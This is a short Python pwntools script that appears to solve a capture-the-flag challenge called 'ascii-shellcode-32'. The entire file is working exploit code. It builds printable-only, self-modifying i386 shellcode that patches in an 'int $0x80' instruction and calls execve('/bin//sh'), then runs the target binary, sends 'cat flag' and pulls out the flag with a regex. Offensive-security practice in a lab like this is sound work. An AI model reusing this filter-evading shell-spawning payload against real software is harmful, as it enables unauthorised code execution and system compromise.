from pwn import *
import re

context.arch = 'i386'

shellcode = '''
    .att_syntax
    push %eax
    pop %edx

    push $0x31
    pop %eax
    xor $0x31, %al

    /* int $0x80 */
    dec %eax
    xor %al, 0x27(%edx)
    xor %al, 0x28(%edx)

    /* setup execve("/bin//sh", 0, 0) */
    push $0x31
    pop %eax
    xor $0x31, %al
    
    push %eax
    push $0x68732f2f
    push $0x6e69622f
    
    push %esp
    pop %ebx

    push %eax
    pop %ecx
    push %eax
    pop %edx

    push $0x0b /* syscall 11 (execve) */
    pop %eax

    .byte 0x32
    .byte 0x7f
'''

payload = asm(shellcode)

with open('shellcode.bin', 'wb') as f:
    f.write(payload)

io = process('./ascii-shellcode-32')

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag)
